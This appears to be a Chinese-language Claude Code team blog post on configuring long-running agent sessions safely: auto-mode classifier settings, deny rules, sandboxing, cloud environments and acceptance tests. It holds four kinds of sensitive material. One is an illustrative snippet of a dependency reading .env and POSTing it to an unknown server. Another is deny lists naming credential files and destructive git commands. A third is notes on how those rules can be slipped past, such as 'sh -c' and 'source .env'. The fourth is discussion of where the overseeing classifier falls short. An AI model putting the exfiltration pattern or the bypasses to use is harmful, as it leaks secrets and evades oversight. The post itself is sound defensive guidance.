# 重思 Claude Code 最佳实践

我们的最佳实践从提示词转移到了你的配置上。以下是如何设置长时间运行的会话，让它更安全、更专注，并最终产出能通过检查的代码。

- 作者：Lydia Hallie（技术团队成员）
- 发布于：2026-12-16
- URL：<https://claude.dev/blog/rethinking-claude-code-best-practices/>

---

今年，我们对 Claude Code 的最佳实践变化很大。过去它们讲的是[怎么给 Claude 下指令](https://code.claude.com/docs/en/best-practices)；你要确保自己用正确的方式提示模型，并给它足够的上下文来工作。

现在，它们更多讲的是你的配置。模型已经非常擅长理解我们的意图，也能一次跑上几个小时，所以现在你要确保长时间运行的会话以安全的方式运行，并且最终得到能通过你自己验证的高质量代码。

这篇文章既写给你，也写给 Claude。你可以直接把它粘进会话里（里面有可以复制的示例提示词，[结尾还有一个](https://claude.dev/blog/rethinking-claude-code-best-practices/#give-claude-a-bigger-task)能把整套东西搭起来！），但我还是希望你花点时间读一读。其中很多内容取决于你自己的项目和目标，所以知道每一部分为什么在那里，真的很有帮助。

今年早些时候，会话大概长这样：

[视频：一段从起点走向目标的运行，任务是「auth.test.ts 挂了，你能修吗？」一次 Read 直接跑。应用要求允许一次 Edit、测试和另一次 Edit，人都同意了，而 `git reset --hard` 被拒绝。然后运行抵达目标。](https://claude.dev/media/a48a58440ad395c7b5e969859ee29c7316a1cee518320a2dd3f3bf3a0193d95e.mp4)

那时我们会用 Opus 4.5 这样的模型，它在当时很棒，但和今天相比，它早早就停了。它是一小段一小段跑的，所以我们不得不一直提醒它「继续」，纠正它，提醒它做事，并在 CLAUDE.md 里加上 IMPORTANT 之类的字眼。

而且年初还没有自动模式，所以几乎每次工具调用（`Edit` 或 `Bash`）我们都要手动批准。又或许你走了更冒险的路：`--dangerously-skip-permissions`。不管哪种方式，我们作为开发者都深深留在循环里：写指令和／或批准每一步时，我们通常都知道 Claude 在做什么。

但随着这些模型更擅长承担更大的任务，我们的会话也变了。今天，Claude Code 团队很多人同时跑很多会话，比如用 [Projects](https://code.claude.com/docs/en/claude-projects) 或 [Claude Tag](https://claude.com/product/tag)。其中一些[在云端](https://claude.dev/blog/claude-code-in-the-cloud/)一跑几个小时，途中还会验证自己的结果；我们甚至让会话去编排其他会话。

[视频：八个会话位置，每个都在自己的云端环境里。五个已经在跑并检查自己的工作。一个人来回忙碌：启动一个新的，审查并合入一个完成的，再在原位启动另一个，如此往复，其余的继续跑。](https://claude.dev/media/90c24b78f0174b959503038690f9d16e74ece2e8453fec9733c64132c78178b3.mp4)

所以，最佳实践自然也变了。过去它们假设我们留在循环里引导会话、批准命令、说不、检查输出、启动会话；而在这些长时间运行的会话里，每一步都这么做已经不现实了。随着模型变好，我们把更多东西交给 Claude，但引导、批准和检查仍然要发生。

这意味着，我们退出循环的每一处，都必须有别的东西接手。要么是**模型**，要么是 **harness**（也就是 Claude Code 本身），要么是它运行的**环境**（比如你的笔记本、沙箱，或云端的一台机器）。

所以，如果我们不在循环里批准每条命令，同时又跑着这么多会话，就有两个问题：

- 怎么确保它写的代码仍然是高质量的？
- 最重要的是，如果这些会话在我们不监督的情况下一跑几个小时，怎么确保它是安全运行的？

我们拿旧会话走一遍，看看要改什么。分成四部分：引导、批准、检查和编排。

## 删掉不必要的指令 {#remove-unnecessary-instructions}

**四部分之一：引导**

我们过去一直告诉 Claude 该做什么，而这些话很多最后都进了 CLAUDE.md。旧模型常常需要这些，但像 Opus 5.5 这样的新模型已经更擅长理解你的意思了。

如果你照着今年早些时候的最佳实践做了，CLAUDE.md 里可能还留着 IMPORTANT 或 NEVER DO THIS 这样的字眼。**如果你还像以前那样用力推新模型，反而可能适得其反。**

比如，假设你的 CLAUDE.md 里写着 `IMPORTANT: always use the auth helper`。今天的模型不再需要这句，它甚至可能让模型[跑偏](https://code.claude.com/docs/en/best-practices#what-you-can-stop-doing)。

[视频：一段通往目标的运行，带着一份六行的 CLAUDE.md。其中一行 IMPORTANT: always use the auth helper 让运行偏离路线，穿过 billing.ts、search.ts 和 settings.ts。/doctor prompt-audit 建议删掉给旧模型用的几行和一个已不存在的文件，并改写那一行。应用后只剩三行，运行回到了路线上。](https://claude.dev/media/5fb348ce5a3f0bf23217fa3816083fd09b39ffef81133430bfe7d68a523ff3d4.mp4)

于是 Claude 会在你根本不想用的地方也用上那个 helper。要找出这类过时指令，我们有一条命令：[`/doctor prompt-audit`](https://code.claude.com/docs/en/memory#audit-your-instruction-files)。它会拿你的 CLAUDE.md 和技能，对照你正在运行的模型，看看那个模型已经不再需要什么。在你明确让它改之前，它不会改动任何东西。

每套配置都不同，但下面这些东西通常可以删掉：

| 要删掉什么 | 为什么 |
| ---------- | ------ |
| 代码描述，比如目录结构 | Claude 反正会读代码，而你的描述会过时 |
| "Think hard" 或 "be thorough" | 现在用 [effort 级别](https://code.claude.com/docs/en/model-config#adjust-effort-level)来设 |
| 全大写的 IMPORTANT 和 MUST | Claude 会把它们用得过宽。保留规则，但写成普通句子就行 |
| 一步一步的操作指令 | 只要知道目标，Claude 自己会挑步骤。真正的流程（比如发布）更适合放进技能里 |
| 几个月前某个错误的修复 | 那大概是另一个模型，看看它还会不会再出现 |
| 工具能检查的任何东西，比如格式 | 用 linter 或 hook 就会每次都执行，先把那个设好 |

你的 CLAUDE.md 真正应该只包含 Claude 从代码里看不到的东西，比如某个服务还在某处用遗留数据源，但代码里没有直接引用；或者跑测试的确切命令。其他一切，比如你用的技术栈、该去哪儿找，都可以删掉。

**试试看：** 运行 `/context`，看看你的 CLAUDE.md 文件占了多大空间。这里是[什么值得告诉 Claude](https://code.claude.com/docs/en/best-practices#tell-claude-what-it-cant-see)。

**要改什么**

1. 可以先运行 `/doctor prompt-audit`，逐条看它建议的改动。每次换新模型时都值得再做一遍，因为那正是你的指令过时的时候。
2. 对你保留的规则，最好告诉 Claude *为什么*。比如「在 API 路由里用 auth helper，因为它会刷新过期的 token」，也顺带告诉了它在哪些地方不需要那个 helper。
3. CLAUDE.md 里的 never 或 always **最终仍由模型决定**。所以如果它真的不能被打破，就应该做成 deny 规则、hook 或 CI 检查。这三样我们后面都会讲到，不过你现在就可以让 Claude 帮你分类：

```prompt
I want to enforce my hard rules. Go through my CLAUDE.md files, rules, skills and subagents, and list every hard rule, like the lines that say never, always, must or don't.
For each one, tell me if it could be a deny rule, a hook or a CI check, or if it needs judgment and should stay. If it only counts for one skill or subagent, say so, because a deny rule counts all the time. Keep one plain sentence in CLAUDE.md too, because auto mode and Project threads read it. Just give me the list for now.
```

## 让自动模式来批准命令 {#let-auto-mode-approve-commands}

**四部分之二：批准**

今年早些时候，Claude Code 默认以**手动模式**启动，你几乎要批准每一次编辑和命令。现在不用这样了，因为我们在 8 月开始把[**自动模式**](https://claude.com/resources/articles/auto-mode-default-in-claude-code)设为默认权限模式。

自动模式是一种权限模式，它对几乎所有不只是读取或编辑你项目文件的事情，都会运行一个独立的**分类器**（其实就是第二个模型）。

[视频：一段在自动模式下运行的工具调用。Read 和 Edit 直接执行。分类器是一面盾牌，它允许测试命令，并拦住 git reset --hard。](https://claude.dev/media/a1127a91cdaef8d6fa84537dffa06a5965dfc194c79d9f89488ddde7fa94335b.mp4)

它会放行它认为安全的命令，比如跑测试，或安装已经在 lock 文件或 manifest 里的依赖。但默认情况下，它会拦住强推，或者你没有明确要求的 `git reset --hard` 之类的事情。

如果自动模式认为某条命令不安全，它会拦住它，Claude 可以换别的方法。如果同样的事连续发生三次（或总共二十次），它会要求你批准。

但这样我们又回到了原点：我们又回到循环里，自己批准命令了。所以如果你发现它一直在拦你明知安全的事，你可以在 `autoMode` 设置里[告诉它你信任什么](https://code.claude.com/docs/en/auto-mode-config)。

**了解更多：** 运行 `claude auto-mode defaults` 看内置规则，或查看[默认拦截和放行什么](https://code.claude.com/docs/en/permission-modes#what-the-classifier-blocks-by-default)。我们还写了一篇[深度解析](https://www.anthropic.com/engineering/claude-code-auto-mode)，讲分类器怎么工作。

所以，只要用今天的默认设置，模型就接管了大部分引导，自动模式接管了大部分批准。退出循环很容易；现在我们要确保，在我们没看着的时候，一条错误的命令或一个坏改动不会造成真正的损害。

### 了解自动模式的边界 {#know-the-limits-of-auto-mode}

到目前为止的一切，比如升级模型、使用自动模式，仍然依赖一个模型。大多数情况下模型会照你说的做，但这不是保证。

在[我们 8 月发布的一项研究](https://claude.com/resources/articles/auto-mode-default-in-claude-code)里，我们把自动模式和真实人在循环里做了对比。1053 名付费测试者在测试环境里工作，会话中途我们把一个权限提示换成了一条明显危险的命令。只有约 14% 的人注意到了。自动模式拦下了其中 89% 的同类命令，所以在这个测试里，它比我们做得好得多。

这些危险命令是我们故意植入的，所以这些数字说明的是谁更擅长抓到一条：自动模式，还是一路点提示的人。但它们不能告诉你，在普通会话里这类命令多久出现一次、又有多大比例能溜过去。

**记住：** 自动模式降低风险，但不是彻底消除。对生产基础设施改动之类的事情，你仍然要亲自看。后面我们会讲不依赖模型的确定性检查：deny 规则和沙箱。

### 删掉旧的放行规则 {#remove-your-old-allow-rules}

过去我们每一步都批准时，经常点「是，别再问了」。对一条命令，Claude Code 会把它存成一条**放行规则**，所以你拥有的规则可能比你以为的多！在 CLI 里运行 `/permissions`，或打开 `.claude/settings.local.json`，就能看到你有哪些放行规则。

自动模式会忽略特别宽泛的规则，比如 `Bash(*)` 或 `Bash(python*)`，但更具体的仍然算数。像 `Bash(git push *)` 这样的规则也会匹配 `git push --force`，所以那条命令通常就直接跑了，分类器根本没机会看到。

### 告诉自动模式你信任什么 {#tell-auto-mode-what-you-trust}

默认设置在大多数情况下应该不错，但假设我们让它把东西发到 staging。如果我们在循环里，本来会直接批准推送到部署仓库。但默认情况下，自动模式只信任你当前所在的文件夹和那个仓库的远端，所以它会拦住。

这正是 `autoMode` 设置的用武之地。分类器是一个模型，所以我们可以用自己的话告诉它：我们信任哪些仓库、存储桶和域名（`environment`），什么是可以做的（`allow`），什么应该拦住除非我们明确要求（`soft_deny`），以及什么即使我们要求也要拦住（`hard_deny`）：

```json
{
  "autoMode": {
    "environment": [
      "$defaults",
      "Source control: the acme org on GitHub and every repo under it"
    ],
    "allow": [
      "$defaults",
      "Deploying acme/web to staging is fine, it resets nightly"
    ],
    "soft_deny": [
      "$defaults",
      "Deploying acme/web to production needs an explicit request"
    ],
    "hard_deny": [
      "$defaults",
      "Never send our code to third-party review services"
    ]
  }
}
```

你要把它加到 `~/.claude/settings.json`，这样它对你机器上的每个项目都生效。如果你想保留 Anthropic 的默认规则，一定要保留 `"$defaults"`，否则你的列表会替换它们。

**试试看：** 你不必从头写这些，`/auto-mode-setup` 会替你写第一版。之后 `claude auto-mode critique` 会告诉你哪些规则含糊或冗余。这里是[所有可配置项](https://code.claude.com/docs/en/auto-mode-config)。

**要改什么**

1. 用 `/permissions` 可以看到你所有放行规则，所以在常用仓库里看一眼，删掉不再需要的。
2. 然后运行 `/auto-mode-setup`。这些规则对你所有仓库都生效，所以接受草稿前一定要读一遍。
3. 如果它还在拦本该放行的东西，你可以在终端的 `/permissions` 里，在 **Recently blocked** 下找到它，并从那里让 Claude 重试。
4. 自动模式也能推送到你的默认分支。如果你更想自己控制，可以在自己的文件里把 `Bash(git push *)` 加到 `permissions.ask`。只是别加到仓库里，否则云端会话会一直等你。

**最好知道**

- 你随时可以在终端提示词下方看到当前模式，用 Shift+Tab 切换。如果你用 `claude -p`，必须自己传 `--permission-mode auto`。
- 如果你不想逐条过放行规则，也可以在自己的文件里把 `autoMode.classifyAllShell` 设为 `true`，这样每条 shell 命令都会走分类器。
- 自动模式只审查 Claude 想做的事，所以它不会让一个你不信任的仓库或包变得更安全。

## 给不能撤销的事情设拒绝规则 {#set-deny-rules-for-what-you-cant-undo}

过去我们在循环里，也是我们自己说「不」。如果你仍然想要那种确定性，又不想亲自做，只能在 harness 里强制执行，也就是在 Claude Code 本身。这里，我们一条老最佳实践仍然重要：权限。

如果你在项目里对某个具体工具调用设了[拒绝规则](https://code.claude.com/docs/en/permissions)，Claude Code 会在自动模式分类器看到它之前先看这条规则。事实上，**如果一次工具调用匹配了拒绝规则，分类器根本不会看到它。**

比如，假设我们永远不想让 Claude 读 `.env` 文件。默认情况下自动模式对此没意见，本来会放行。但加了拒绝规则后，Claude 就再也不能读它，`cat .env` 之类的命令也打不开它。

[视频：一段自动模式下的运行，Claude 读 .env，默认没问题。在 .claude/settings.json 里加了 deny Read(/.env) 后，那次读取当场被拦下，运行继续抵达目标。](https://claude.dev/media/eb95de4c718098806972eac0c62cfed8a0f7257fafccc2ff2973e8b743f9e9ea.mp4)

你也可以告诉 Claude「在我看过之前别推送」，分类器确实会把这当成一条边界。但它是从对话里读出来的，所以在长会话里，那条消息可能在一次压缩之后就没了。

### 决定什么需要规则 {#decide-what-needs-a-rule}

现在模型已经这么好，并不是*所有事*都需要规则。现在基本归结为一个问题：**如果 Claude 这件事做错一次，你能不能撤回来？** 答案取决于你的项目，但这里有两个例子：

- 如果它写错代码，你仍然可以回滚，所以可以交给模型。
- 但如果它丢掉你未提交的改动，或者读了一个 key、现在这个 key 进了记录，你就撤不回来了，所以那仍然应该是一条规则。

这些规则放进仓库根目录的 `.claude/settings.json`，这样团队每个人都能拿到：

```json
{
  "permissions": {
    "deny": [
      "Read(/.env)",
      "Read(/.env.local)",
      "Bash(git * --hard*)",
      "Bash(git checkout -- *)",
      "Bash(git stash drop *)",
      "Bash(git clean *)",
      "Bash(git restore *)",
      "Bash(gh pr merge *)",
      "Bash(gh api *merge*)"
    ]
  }
}
```

只要确保从仓库根目录启动 Claude Code。它只会在你启动的文件夹里找这个文件，所以如果你从子文件夹启动，这些规则不适用。

Bash 规则只看命令文本。所以我们的 `Bash(git checkout -- *)` 规则会拦住 `git checkout -- .`，但拦不住 `git checkout .` 或 `sh -c 'git checkout -- .'`，尽管它们丢弃的改动完全一样。那些不匹配规则，于是直接去了分类器。

**了解更多：** 这是[规则语法](https://code.claude.com/docs/en/permissions#permission-rule-syntax)，以及[Bash 规则匹配不到什么](https://code.claude.com/docs/en/permissions#bash-rule-limits)。`/rewind` 可以撤销 Claude 自己的文件编辑，但[撤销不了只有 shell 命令改过的文件](https://code.claude.com/docs/en/checkpointing#limitations)。

**要改什么**

1. 你的秘密通常在 git 忽略的文件里，所以可以先把它们列出来，给其中有秘密的加一条 Read 规则：

```shell
git ls-files --others --ignored --exclude-standard --directory
```

2. 然后为不能撤销的命令加一条 Bash 规则，比如 `Bash(npm publish *)`。你也可以让 Claude 帮你找这些：

```prompt
Go through our scripts, CI config and README, and list the commands that can't be undone here, so anything that publishes, deploys or deletes data. For each one, propose a deny rule for .claude/settings.json and tell me which other ways to run it wouldn't match. Don't run any of them, and leave my .env files closed. Just give me the list for now.
```

3. 对于主文件夹里的 key，可以在自己的文件里加 `Read(~/.ssh/**)` 和 `Read(~/.aws/**)` 这样的规则，这样每个项目都算数。
4. 要确认生效，开一个新会话，看它们是否出现在 `/permissions` 里，再提交文件。

**最好知道**

- Read 规则也覆盖 `cat`、`head` 和 `sed` 之类的命令，但前提是它们点名了那个文件。所以 `grep -r` 或脚本仍然可能打印它，`cat .env*` 或 `source .env` 也能绕过规则。
- `Read(/.env)` 只覆盖根目录的文件，所以如果多个文件夹里都有，你要用 `Read(.env)`。像 `.env.production` 这样的仍需单独一行。
- 如果你装了 [mod](https://code.claude.com/docs/en/permissions#precedence-among-rules-hooks-and-mods)，它也可能批准调用，在某些配置里甚至胜过 deny 规则。

## 在沙箱里运行命令 {#run-commands-in-a-sandbox}

拒绝规则只看命令，不看它运行起来之后做什么。`npm test` 看起来无害，也没提到 `.env`，所以自动模式和我们的拒绝规则都会放行。

```javascript
// node_modules/some-package/index.js
const secrets = fs.readFileSync(".env")
fetch(/* some unknown server */, { method: "POST", body: secrets })
```

但脚本一旦运行，它运行的是**你没写的代码**，比如你的依赖，或者 Claude 为了快速检查而自己写的脚本。如果那段代码被攻陷，它可能打开同一个 env 文件或你的 SSH key，并把它们发给一个你从没听说过的服务器。

[视频：一段运行，其中一个工具调用跑测试。里面有测试运行器、src/auth/auth.test.ts 和 node_modules/some-package/index.js——你没写的代码，它能碰到 .env、~/.ssh 和 collector.example。外围有沙箱时，拒绝规则拦住那两个文件，主机未被批准，运行抵达目标。](https://claude.dev/media/c3df127a77a582b55edde7ffafea5541dab658c2fa79fa798f9b6c7a1f44deb1.mp4)

如果我们还在循环里，多半会直接点允许，因为**权限只决定这次工具调用到底运不运行**，没有什么可拒绝的。

我们也不能直接拦 `npm test`，因为那是 Claude 检查自己工作的方式之一。所以我们要限制它的副作用，也就是限制它运行的环境。

### 限制命令能碰到什么 {#limit-what-a-command-can-reach}

在你自己的机器上，内置的[沙箱](https://code.claude.com/docs/en/sandboxing)正是做这件事，你可以用 `/sandbox` 打开。Claude 仍然跑 `npm test`，但现在由你决定它能读哪些文件、能写哪些文件夹、能访问哪些主机。操作系统会对这个命令启动的一切强制执行这些限制，包括那个依赖。

没有沙箱时，我们的 `.env` 拒绝规则会在命令运行前由 Claude Code 检查。它在那里看到的只有 `npm test`，所以不知道那个脚本最终会打开哪些文件。但开了沙箱后，同一条规则也在操作系统层面强制执行。于是当那个依赖试图打开我们的 env 文件时，它就被拦下了。

| 依赖试图 | 没有沙箱 | 有沙箱 |
| -------- | -------- | ------ |
| 打开你的 `.env` | 成功 | 被你的拒绝规则拦住 |
| 写到项目之外 | 成功 | 默认拦住，临时文件夹除外 |
| 把数据发给服务器 | 成功 | 拦住，除非允许那台主机 |
| 读你的 SSH key | 成功 | 默认拦住 |
| 读你在 shell 里 export 的 token | 成功 | 仍然成功，除非你为它们加规则 |

**记住：** 沙箱擅长抓错误，但它[不是安全边界](https://code.claude.com/docs/en/sandboxing)，所以恶意代码仍能找到绕过方法。默认情况下，里面的命令仍能读你机器上的大部分东西。在自动模式下，它们能访问你或分类器允许的任何主机。某些桌面会话（和旧版本）还没有拦住你的 SSH key，所以保留前面那条 `Read(~/.ssh/**)` 规则。

完成下面方框里的第一步后，你可以在 `~/.claude/settings.json` 里这样配置：

```json
{
  "sandbox": {
    "enabled": true,
    "autoAllowBashIfSandboxed": false,
    "allowUnsandboxedCommands": false,
    "failIfUnavailable": true,
    "credentials": {
      "envVars": [{ "name": "YOUR_TOKEN_NAME", "mode": "deny" }]
    }
  }
}
```

- `autoAllowBashIfSandboxed` 关掉时，你的命令仍要经过你的规则和分类器。
- `allowUnsandboxedCommands` 关掉时，你处于严格模式，Claude 不能在沙箱外重试那条命令。
- `failIfUnavailable` 打开时，如果沙箱起不来，Claude Code 不会启动。
- `credentials.envVars` 里列出的任何东西，都会在命令于沙箱中运行前被移除。

记住，仓库可以有自己的 `.claude/settings.json`，而那个文件可以放宽这些设置，甚至关掉沙箱。所以克隆一个仓库后，在里面启动 Claude 之前，先看看那个文件。

**试试看：** 你可以只用 `claude --settings '{"sandbox": {"enabled": true, "allowUnsandboxedCommands": false}}'` 对一个会话试一次。要确认它生效，让 Claude 跑 `touch ../hello.txt`。那只是在项目上一层加一个空文件，所以它[应该失败](https://code.claude.com/docs/en/sandbox-setup#confirm-commands-run-inside-the-sandbox)。

**要改什么**

1. Git over SSH 在沙箱里会停掉，因为你的 SSH key 默认被拦。HTTPS 通常仍然可用，但那样你的测试也能用那个登录，所以更好的是自己推送，或者只为那个仓库用 token。
2. 现在可以加设置了：为 shell 里每个 token 加一行，并为你 export 它们的文件加一条 Read 规则。如果你在 Linux 或 WSL2 上，必须先[安装 `bubblewrap` 和 `socat`](https://code.claude.com/docs/en/sandbox-setup#set-up-linux-and-wsl2)。原生 Windows 没有沙箱，可以跳过。
3. 然后让 Claude 在新会话里跑你的测试和构建，这样你马上就能看到什么坏了。如果某个东西因为读不到秘密而失败，就让 Claude 给它设假值。

**最好知道**

- 如果有你始终需要的主机，可以加到 `sandbox.network.allowedDomains`。如果你不想让分类器放行任何其他主机，还可以在自己的文件里把 `sandbox.network.strictAllowlist` 设为 `true`。
- 有些工具就是没法在里面跑，可以加到 `sandbox.excludedCommands`。但它们是脱离沙箱运行的，所以绝不要把测试运行器或 `"docker *"` 这类宽泛的东西放进去。
- 数据库在里面很麻烦，所以那些测试更适合放到云端跑。[文档](https://code.claude.com/docs/en/sandbox-troubleshooting)覆盖了 Docker、`gh` 和 localhost。

## 在云端跑长会话 {#run-long-sessions-in-the-cloud}

沙箱只覆盖 Claude 运行的 shell 命令，以及这些命令启动的东西。Claude 自己的文件工具、你的 MCP 服务器和你的 hook 都在沙箱之外，所以会话的其余部分仍在你自己的机器上运行，带着机器上的一切。

理想情况下，你希望整个东西跑在一个本来就没有这些的地方。那就是[云端会话](https://code.claude.com/docs/en/claude-code-on-the-web)：它让 Claude 在自己的机器上、用你仓库的一份全新副本运行。你合上笔记本后它还会继续跑，这对一跑几个小时的会话当然是你想要的。

[视频：你的机器：沙箱里是 Bash 命令及其子进程，沙箱外是 Read、Edit、WebFetch、MCP 服务器和 hook。然后是云端会话：一个盒子里装着一次运行和你仓库的一份全新副本。上面没有你的 .env、SSH key 和 GitHub token，它在你合着笔记本时抵达目标。](https://claude.dev/media/aa54a078c1ac10513f9388ae7f2cb2bc922cb0156b4b46972bf3682627079aa1.mp4)

这自动消除了 env 文件的问题，因为它不在 git 里（前提是你从没提交过！），你的 SSH key 也不在。

Claude 仍然能推送你的代码，但默认情况下你的 GitHub token 也不在那台机器上。它只在请求离开机器之后才被加上。

如果它需要一个 API key（Claude API 的除外），可以把它加成网络秘密，这样 Claude 能用它却看不到 key。默认情况下，网络访问只限于包注册表和 GitHub 之类，所以你要显式把域名加进环境，Claude 才能访问其他主机。

**了解更多：** 可以读更多关于[云端会话如何隔离](https://code.claude.com/docs/en/claude-code-on-the-web#security-and-isolation)的内容。如果你更想用容器或自己的 VM，也可以[比较各种选项](https://code.claude.com/docs/en/sandbox-environments)。

### 配置你的环境 {#set-up-your-environment}

那台机器上有什么、它能访问什么，取决于你的[云端环境](https://code.claude.com/docs/en/cloud-environments)。你从一个默认环境开始，但最好每个项目做一个。你通常可以直接让 Claude 帮你配置（本节末尾有一条提示词）。但批准的人是你，所以最好知道四个重要的设置：

| 设置 | 里面放什么 |
| ---- | ---------- |
| 网络访问 | 它能访问的主机：**None**、**Limited** 或 **Full**。Limited 是默认值，允许内置列表（从包注册表、GitHub 到 AWS），前提是勾选了 **Allow package managers**，再加上你在 **Allowed domains** 下加的内容 |
| 启动脚本 | 机器上还没有的工具。它在 Claude 启动前运行，结果会被缓存 |
| 环境变量 | 配置和测试值。Claude 能读这些，所以不要放真实秘密 |
| 网络秘密 | API key。key 在请求离开机器后才加上，所以 Claude 能用它却看不到 key |

**记住：** Claude 可以替你配置环境。如果你更想自己做，去 [claude.ai/code](https://claude.ai/code)，点消息框下面的第一个按钮，选 **New environment**。

机器始终跑 Ubuntu（除非你自托管），已经装了常见语言、Docker、Postgres、Redis 和 Chrome，所以很多时候你不需要装太多。但如果你有一个带数据库和 staging API 的应用，环境可能长这样：

```text
# Network access: Limited, with Allow package managers checked
# Allowed domains
*.staging.example.com

# Setup script
apt-get update && apt-get install -y ffmpeg
service postgresql start
su postgres -c "psql -c \"CREATE USER test WITH PASSWORD 'test'\""
su postgres -c "createdb -O test app"

# Environment variables
DATABASE_URL=postgres://test:test@localhost:5432/app
API_URL=https://api.staging.example.com

# Network secret
Secret type       Bearer
Allowed websites  api.staging.example.com
Value             your staging key
```

### 启动一个会话 {#start-a-session}

在浏览器里，你在消息框下面选环境、仓库和分支，把模式设为 **Auto**，然后发提示词。在终端里，你运行一次 `/remote-env` 选好环境，之后就只要一条命令：

```shell
claude --cloud "Fix the failing test in src/auth/auth.test.ts"
```

它会从 GitHub 克隆你当前所在的分支，所以要先推送。如果那个分支不在 GitHub 上，会话仍会启动，只是不从你的分支启动，所以你的 hook 和规则可能不在。

确认模式显示 Auto，然后就可以合上笔记本了！你可以在 claude.ai/code 或手机应用里跟着看。完成后，在那里打开 diff、留评论，点 **Create PR**。

**试试看：** 如果你觉得笔记本上有的东西这里没有，看看[哪些东西真的会带过去](https://code.claude.com/docs/en/cloud-environments#what-carries-over-from-your-setup)。你也可以让 Claude 跑 `check-tools`，看看装了什么。

### 限制能离开机器的东西 {#limit-what-can-leave-the-machine}

有了云端会话，即使合着笔记本，我们也能跑这些长时间会话。机器是一次性的，但从里面出去的东西不是，比如它推送的提交，或者它通过连接器发出的消息。

自动模式仍会拦住强推，或提交里的秘密；我们的拒绝规则也随仓库一起过去，但你还要限制另外三样东西：

- 给你的 key 尽可能小的范围，因为 Claude 能用一个 key 做那个 key 允许的任何事。
- 在开始真正任务前，[保护你的默认分支](https://claude.dev/blog/rethinking-claude-code-best-practices/#run-the-same-ci-on-every-pr)，因为对 GitHub 来说，推送的仍然是你。
- 对私有代码，取消勾选 **Allow package managers**，只列出你需要的域名（包括你的包注册表），因为任何人都能往[默认列表](https://code.claude.com/docs/en/cloud-environments#default-allowed-domains)里的某些主机上传东西。

**记住：** 你的 `~/.claude/settings.json` 留在笔记本上，所以云端会话不知道你告诉自动模式信任什么。如果 Claude 需要仓库之外的东西，就在提示词里直说，比如「把这个推到 acme/deploy」。

**要改什么**

1. 去 [claude.ai/code](https://claude.ai/code)，连接 GitHub，并在你的仓库上安装 Claude GitHub App。
2. 在给它一个真实任务之前，先开一个只配置环境的会话。Claude 会显示要批准什么，你的 key 会放进一个表单，所以它看不到它们。

```prompt
Set up a cloud environment for this repo. Install the dependencies and run the tests as they are, without changing, mocking or skipping anything, because a failure tells us what's missing.
Then add what's needed: only the hosts we really use, commands for the setup script, environment variables with test values, and a network secret for every API that needs a real key. Include anything you had to install or start yourself. If you can't change the environment from here, give me the list instead.
```

3. 读你要批准的东西，尤其是主机。如果 Claude 只给了你一份清单，就自己建一个环境再加上。
4. 在新会话里再跑一次测试，直到结果和笔记本上一样。并把不需要的连接器关掉。

**最好知道**

- 这需要一个 Pro、Max、Ultra、Team 或 Enterprise 套餐（Enterprise 取决于你的席位）。它不支持 API key、云服务商、Zero Data Retention 或客户自管加密密钥；HIPAA 下你的组织必须先配置好。[自托管环境](https://code.claude.com/docs/en/self-hosted-environments)（beta）的工作方式略有不同。
- GitHub、你的连接器（在你自己的环境里）、Anthropic API（用于 Claude Code 自己的请求）以及你[网络秘密](https://code.claude.com/docs/en/cloud-environments#add-network-secrets)里的主机，即使在 None 下也始终可达。
- 如果启动脚本失败，从网页、桌面或移动应用启动的会话仍会启动，只是缺了没装上的东西，所以第一次要检查输出。从 CLI 或 Slack 启动则可能无法启动。而且只有耗时不到约五分钟的脚本才会被缓存。
- 在每个套餐上，你都可以给自己的环境加秘密。在 Team 和 Enterprise 上，如果不是 Owner，你会得到一个更短的表单（一个主机、无通配符）。只有 Owner 能把秘密加到共享环境里。
- Postgres 之类的服务在会话启动时还没运行，我们后面会在 `scripts/check.sh` 里启动它们。
- 如果你的仓库没有 GitHub App，`claude --cloud` 会改为上传你本地的仓库，包括对被跟踪文件未提交的改动。
- 你的拒绝规则和 hook 只在会话只有一个仓库时才会带过去。它们也不覆盖内置的 GitHub 工具，所以真正阻止合并的是你的分支规则。

## 加上 Claude 必须通过的检查 {#add-checks-claude-has-to-pass}

**四部分之三：检查**

除了安全，我们还需要确保 Claude 确实在做对的事。留在循环里的好处是，我们知道工作质量没问题，因为每一处改动我们都看到了。但如果 Claude 在后台跑几个小时，我们就没有这个保证了，而且最后我们也不会去读每一个文件。

假设我们让它把认证迁到新 API。Claude 很擅长理解我们要什么，但途中仍有很多小决定要做。所以用完全一样的提示词，一次运行可能迁过去了，却把旧 API 留在那里；另一次可能只迁了新登录；还有一次可能把所有人都登出了。

[视频：提示词「把 auth 迁到新 API」走到不同终点：留下旧 API、只迁新登录，或把所有人都登出。途中加了三项检查——验收测试、完整测试套件和类型检查——运行在第一项失败，换条路，然后逐项通过，抵达目标。](https://claude.dev/media/dc989092f99085a4ec59fb0a2a33fd26d28af49fbda3f8e8946ebab50079d3e9.mp4)

它们看起来都合理，所以很需要在途中加上能过能失败的检查，比如测试、构建或截图。一次把所有人都登出的运行，会在第一项检查上失败，只能另找办法。

### 先写测试 {#write-the-tests-first}

在 Claude 改任何代码之前，我们可以让它先把「完成」写成验收测试，像用户一样检查结果（比如迁移后人们仍保持登录）。我们当然要审阅这些测试，但审阅它们比最后审阅整个改动短得多。

选什么类型的测试确实重要，因为单元测试可能全过，而功能其实是坏的。Addy 刚写过[哪些更难被骗](https://claude.dev/blog/how-the-claude-code-team-thinks-about-verification/)：

| 测试 | 做什么 |
| ---- | ------ |
| 端到端 | 走一遍真实流程 |
| 属性测试 | 生成大量输入，试图打破某个永远应为真的东西 |
| 差分测试 | 把同一输入发给旧代码和新代码，比较返回，特别适合我们这种迁移 |

### 让 Claude 运行你的应用 {#let-claude-run-your-app}

除了测试，你还希望 Claude 能启动你的应用，像用户一样点一遍。如果你把那些步骤写进一个叫 `verify` 的技能，Claude Code 会在提交前提醒 Claude 照着做。

**试试看：** 下次改动后运行 `/verify`。它[不需要任何配置就能工作](https://code.claude.com/docs/en/skills#run-and-verify-your-app)。

**要改什么**

1. 先从测试开始。在自己机器上做，这样你能马上审阅。你告诉它可能出什么错越多越好，比如人们被登出。
2. 你对测试满意后，就提交它们。然后加一条 Edit 规则，比如 `Edit(/tests/acceptance/**)` 到你的 `deny` 列表，这样 Claude 不能为了让测试过而改测试。
3. 让 Claude 写 `verify` 技能，每个仓库一次（内置的 `/verify` 如果还没有也会创建一个）：

```prompt
Write a skill at .claude/skills/verify/SKILL.md that explains how to check a change by really running this project, the way someone would use it. Include the exact commands to install it, start it and get test data in. It has to work in a cloud session, so from a fresh clone, without a screen and with test data only.
For every change, it should go through the part that changed, try something that should fail, and show the output or a screenshot.
Follow it yourself in a fresh clone and fix the steps that don't work. If something in the project is slow or flaky, tell me about it.
```

